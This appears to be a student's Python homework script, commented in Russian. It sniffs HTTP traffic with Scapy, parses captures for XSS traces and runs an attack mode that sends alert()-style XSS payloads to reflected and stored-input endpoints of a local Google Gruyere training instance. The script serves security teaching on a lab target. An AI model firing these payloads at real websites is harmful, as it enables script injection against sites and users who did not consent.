#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Поляков_М.А_ДЗ_8_scapy_xss.py

Перехват и анализ HTTP-трафика (Scapy) + рекон и эксплуатация XSS
на учебном сайте Google Gruyere (локальный инстанс).

Режимы:
  recon    — поиск точек входа: формы, поля ввода, ссылки с параметрами
  sniff    — перехват трафика в .pcap (требует root)
  analyze  — разбор .pcap: метод, URL, параметры, заголовки, тела, следы XSS
  attack   — отправка XSS-payload в найденные точки входа

Примеры:
  python3 script.py recon --base http://localhost:8008
  sudo python3 script.py sniff --iface lo --port 8008 -o Ivanov_Ivan_DZ8.pcap
  python3 script.py analyze Ivanov_Ivan_DZ8.pcap
  python3 script.py attack --base http://localhost:8008 --uid test --pw test
"""

import argparse
import gzip
import html
import re
import sys
import zlib
from collections import defaultdict
from urllib.parse import unquote, parse_qsl

from scapy.all import IP, TCP, Raw, sniff, rdpcap, PcapWriter

XSS_RE = re.compile(
    r"(<\s*script|onerror\s*=|onload\s*=|javascript\s*:|<\s*svg|<\s*img|"
    r"<\s*iframe|alert\s*\(|document\.cookie)", re.I)
START_RE = re.compile(r"^(GET|POST|HEAD|PUT|DELETE|OPTIONS|PATCH|HTTP/1\.)")


# ---------- сборка TCP-потоков из пакетов ----------

def build_streams(packets):
    """Пакеты -> {направление: байты}. Порядок по seq, ретрансмиссии отбрасываем."""
    chunks = defaultdict(dict)
    for pkt in packets:
        if IP not in pkt or TCP not in pkt or Raw not in pkt:
            continue
        key = (pkt[IP].src, pkt[TCP].sport, pkt[IP].dst, pkt[TCP].dport)
        chunks[key].setdefault(pkt[TCP].seq, bytes(pkt[Raw].load))

    streams = {}
    for key, parts in chunks.items():
        buf, end = b"", None
        for seq in sorted(parts):
            data = parts[seq]
            if end is not None and seq < end:          # перекрытие/ретрансмиссия
                data = data[end - seq:]
                if not data:
                    continue
            buf += data
            end = seq + len(parts[seq])
        streams[key] = buf
    return streams


def read_chunked(buf, pos):
    """Разбор Transfer-Encoding: chunked. Возвращает (тело, новая позиция)."""
    body = b""
    while pos < len(buf):
        nl = buf.find(b"\r\n", pos)
        if nl == -1:
            return body, None
        try:
            size = int(buf[pos:nl].split(b";")[0], 16)
        except ValueError:
            return body, None
        pos = nl + 2
        if size == 0:
            return body, pos + 2
        body += buf[pos:pos + size]
        pos += size + 2
    return body, None


def decode_body(body, headers):
    """Распаковка gzip / deflate / br. Именно этого не хватало в базовом скрипте."""
    enc = headers.get("content-encoding", "").lower()
    if not enc:
        return body, ""
    try:
        if "gzip" in enc:
            try:
                return gzip.decompress(body), enc
            except Exception:
                return zlib.decompress(body, 16 + zlib.MAX_WBITS), enc
        if "deflate" in enc:
            try:
                return zlib.decompress(body), enc
            except Exception:
                return zlib.decompress(body, -zlib.MAX_WBITS), enc
        if "br" in enc:
            import brotli
            return brotli.decompress(body), enc
    except Exception as err:
        return body, f"{enc} (не распаковано: {err})"
    return body, enc


def parse_messages(buf, is_response):
    """Байты потока -> список HTTP-сообщений."""
    messages, pos = [], 0
    while pos < len(buf):
        head_end = buf.find(b"\r\n\r\n", pos)
        if head_end == -1:
            break
        lines = buf[pos:head_end].decode("latin-1").split("\r\n")
        start = lines[0]
        if not START_RE.match(start):
            break
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()

        body_start = head_end + 4
        if "chunked" in headers.get("transfer-encoding", "").lower():
            body, end = read_chunked(buf, body_start)
            if end is None:
                end = len(buf)
        elif "content-length" in headers:
            try:
                n = int(headers["content-length"])
            except ValueError:
                n = 0
            end = min(body_start + n, len(buf))
            body = buf[body_start:end]
        else:
            nxt = buf.find(b"HTTP/1.", body_start)
            end = nxt if nxt != -1 else len(buf)
            body = buf[body_start:end]

        raw, enc_note = decode_body(body, headers)
        text = raw.decode("utf-8", "replace")

        msg = {"start": start, "headers": headers, "text": text,
                "size": len(raw), "enc": enc_note, "params": []}

        if is_response:
            msg["status"] = start.split()[1] if len(start.split()) > 1 else "?"
        else:
            parts = start.split()
            msg["method"] = parts[0] if parts else "?"
            target = parts[1] if len(parts) > 1 else "/"
            msg["path"], _, query = target.partition("?")
            msg["target"] = target
            for k, v in parse_qsl(query, keep_blank_values=True):
                msg["params"].append(("GET (query)", k, v))
            if "urlencoded" in headers.get("content-type", "").lower():
                for k, v in parse_qsl(text, keep_blank_values=True):
                    msg["params"].append(("POST (body)", k, v))
        messages.append(msg)
        pos = end if end > pos else len(buf)
    return messages


def pair_messages(streams):
    """Соединяем запросы и ответы по перевёрнутому 4-tuple."""
    pairs = []
    for key, buf in streams.items():
        if key[1] > key[3]:          # эвристика: серверный порт меньше клиентского
            continue
        requests_ = parse_messages(buf, False)
        if not requests_:
            continue
        reverse = (key[2], key[3], key[0], key[1])
        responses = parse_messages(streams.get(reverse, b""), True)
        for i, req in enumerate(requests_):
            resp = responses[i] if i < len(responses) else None
            pairs.append((key, req, resp))
    return pairs


# ---------- поиск XSS ----------

def find_payloads(req):
    found = [(src, name, val) for src, name, val in req["params"] if XSS_RE.search(val)]
    path = unquote(req.get("path", ""))
    if XSS_RE.search(path):
        found.append(("URL-путь", "path", path))
    return found


def context_of(text, idx):
    before = text[:idx].lower()
    if before.count("<script") > before.count("</script"):
        return "внутри блока <script> — JavaScript-контекст"
    if before.rfind("<") > before.rfind(">"):
        return "внутри тега — контекст атрибута"
    return "в HTML-теле — текстовый узел"


def show(text, limit):
    return text if len(text) <= limit else text[:limit] + f"\n... [обрезано, всего {len(text)} симв.]"


def analyze(pcap_path, limit):
    print(f"\n=== Анализ файла: {pcap_path} ===")
    packets = rdpcap(pcap_path)
    print(f"Пакетов в файле: {len(packets)}")
    pairs = pair_messages(build_streams(packets))
    print(f"HTTP-пар запрос/ответ: {len(pairs)}\n")

    attacked, reflected, normal_sizes, attack_sizes = 0, 0, [], []

    for n, (key, req, resp) in enumerate(pairs, 1):
        src = f"{key[0]}:{key[1]} -> {key[2]}:{key[3]}"
        print(f"--- #{n}  {src}")
        print(f"ЗАПРОС : {req['start']}")
        print(f"Метод  : {req['method']}   URL: {req.get('target')}")
        for src_, name, val in req["params"]:
            print(f"  параметр [{src_}] {name} = {val}")
        print("Заголовки запроса:")
        for k, v in req["headers"].items():
            print(f"  {k}: {v}")
        if req["text"]:
            print("Тело запроса:", show(req["text"], limit))

        payloads = find_payloads(req)
        if payloads:
            attacked += 1
            print("  >>> XSS-PAYLOAD в запросе:")
            for src_, name, val in payloads:
                print(f"      {src_}: {name} = {val}")

        if resp is None:
            print("ОТВЕТ  : не найден в захвате\n")
            continue

        print(f"ОТВЕТ  : {resp['start']}  ({resp['size']} байт"
              f"{', распаковано из ' + resp['enc'] if resp['enc'] else ''})")
        print("Заголовки ответа:")
        for k, v in resp["headers"].items():
            print(f"  {k}: {v}")
        print("Тело ответа:", show(resp["text"], limit))

        hit = False
        for _, name, val in payloads:
            idx = resp["text"].find(val)
            if idx != -1:
                hit = reflected = True
                print(f"  !!! PAYLOAD ОТРАЖЁН без экранирования (параметр {name})")
                print(f"      контекст: {context_of(resp['text'], idx)}")
                print(f"      фрагмент: ...{resp['text'][max(0, idx-60):idx+len(val)+60]}...")
            elif html.escape(val) in resp["text"] or html.escape(val, quote=False) in resp["text"]:
                hit = True
                print(f"  --- payload отражён ЭКРАНИРОВАННО ({name}) — XSS не срабатывает")
        (attack_sizes if payloads else normal_sizes).append(resp["size"])
        print()

    print("=== СВОДКА ===")
    print(f"Запросов всего: {len(pairs)}, с XSS-payload: {attacked}")
    print(f"Ответов с неэкранированным отражением payload: {reflected}")
    if normal_sizes:
        print(f"Обычные ответы: {len(normal_sizes)} шт., средний размер {sum(normal_sizes)//len(normal_sizes)} байт")
    if attack_sizes:
        print(f"Ответы на атаку: {len(attack_sizes)} шт., средний размер {sum(attack_sizes)//len(attack_sizes)} байт")
    print("Методы:", ", ".join(sorted({r["method"] for _, r, _ in pairs})))


# ---------- перехват ----------

def do_sniff(args):
    bpf = f"tcp port {args.port}" + (f" and host {args.host}" if args.host else "")
    print(f"Интерфейс: {args.iface}, фильтр: {bpf}")
    print(f"Пишу в {args.out}. Остановить: Ctrl+C\n")
    writer = PcapWriter(args.out, sync=True)
    count = [0]

    def handle(pkt):
        writer.write(pkt)
        count[0] += 1
        if TCP in pkt and Raw in pkt:
            first = bytes(pkt[Raw].load).split(b"\r\n", 1)[0][:110].decode("latin-1")
            if START_RE.match(first):
                print(f"[{count[0]:4}] {first}")

    try:
        sniff(iface=args.iface, filter=bpf, prn=handle, store=False,
              timeout=args.timeout or None)
    except KeyboardInterrupt:
        print("\nОстановлено пользователем")
    except PermissionError:
        sys.exit("Нужен root: sudo python3 ...")
    finally:
        writer.close()
    print(f"Сохранено пакетов: {count[0]} -> {args.out}")
    if count[0]:
        analyze(args.out, args.max_body)


# ---------- рекон и атака (через requests) ----------

def do_recon(args):
    import requests
    pages = ["/", "/snippets.gtl", "/newsnippet", "/saveprofile", "/signup", "/login"]
    for page in pages:
        url = args.base.rstrip("/") + page
        try:
            r = requests.get(url, timeout=10, headers={"Accept-Encoding": "identity"})
        except Exception as err:
            print(f"[!] {url}: {err}")
            continue
        print(f"\n=== {url}  [{r.status_code}] ===")
        for form in re.finditer(r"<form.*?</form>", r.text, re.S | re.I):
            block = form.group(0)
            action = re.search(r'action=["\']?([^"\'\s>]+)', block, re.I)
            method = re.search(r'method=["\']?([^"\'\s>]+)', block, re.I)
            fields = re.findall(r'<(?:input|textarea)[^>]*name=["\']?([^"\'\s>]+)', block, re.I)
            print(f"  Форма: action={action.group(1) if action else '?'} "
                  f"method={method.group(1) if method else 'GET'} поля={fields}")
        for link in set(re.findall(r'href=["\']([^"\']*\?[^"\']*)', r.text, re.I)):
            print(f"  Ссылка с параметром: {link}")


PAYLOADS = [
    "<script>alert('XSS1')</script>",
    "\"><img src=x onerror=alert('XSS2')>",
    "<svg onload=alert('XSS3')>",
]


def do_attack(args):
    import requests
    s = requests.Session()
    s.headers["Accept-Encoding"] = "identity"   # чтобы тело читалось без распаковки
    base = args.base.rstrip("/")

    if args.uid:
        for path in (f"/signup?uid={args.uid}&pw={args.pw}&name={args.uid}",
                     f"/login?uid={args.uid}&pw={args.pw}"):
            try:
                s.get(base + path, timeout=10)
            except Exception as err:
                print("[!]", err)
        print(f"Сессия: {s.cookies.get_dict()}")

    probes = []
    for p in PAYLOADS:
        probes += [
            ("GET",  f"/snippets.gtl?uid={p}", None),
            ("GET",  f"/?uid={p}", None),
            ("GET",  f"/{p}", None),                       # отражение в странице ошибки
            ("GET",  f"/newsnippet2?snippet={p}", None),
            ("POST", "/newsnippet2", {"snippet": p}),      # stored XSS
            ("POST", "/saveprofile", {"name": p, "homepage": p, "color": p,
                                      "private_snippet": p}),
        ]

    for method, path, data in probes:
        url = base + path
        try:
            r = (s.post(url, data=data, timeout=10) if method == "POST"
                 else s.get(url, timeout=10))
        except Exception as err:
            print(f"[!] {method} {url[:80]}: {err}")
            continue
        payload = data and list(data.values())[0] or unquote(path)
        mark = "ОТРАЖЁН" if payload in r.text else ("экранирован"
               if html.escape(payload, quote=False) in r.text else "нет")
        print(f"{method:4} {r.status_code} {mark:12} {url[:100]}")
    print("\nТеперь открой в браузере страницу со сниппетами/профилем — "
          "визуальное подтверждение XSS (alert), трафик при этом пишется в pcap.")


def main():
    ap = argparse.ArgumentParser(description="Scapy + XSS на Google Gruyere (учебный стенд)")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("sniff", help="перехват в .pcap")
    p.add_argument("--iface", default="lo")
    p.add_argument("--port", type=int, default=8008)
    p.add_argument("--host", default="")
    p.add_argument("-o", "--out", default="capture.pcap")
    p.add_argument("--timeout", type=int, default=0)
    p.add_argument("--max-body", type=int, default=600)

    p = sub.add_parser("analyze", help="анализ .pcap")
    p.add_argument("pcap")
    p.add_argument("--max-body", type=int, default=600)

    p = sub.add_parser("recon", help="поиск точек входа")
    p.add_argument("--base", default="http://localhost:8008")

    p = sub.add_parser("attack", help="отправка XSS-payload")
    p.add_argument("--base", default="http://localhost:8008")
    p.add_argument("--uid", default="")
    p.add_argument("--pw", default="")

    args = ap.parse_args()
    if args.cmd == "sniff":
        do_sniff(args)
    elif args.cmd == "analyze":
        analyze(args.pcap, args.max_body)
    elif args.cmd == "recon":
        do_recon(args)
    elif args.cmd == "attack":
        do_attack(args)


if __name__ == "__main__":
    main()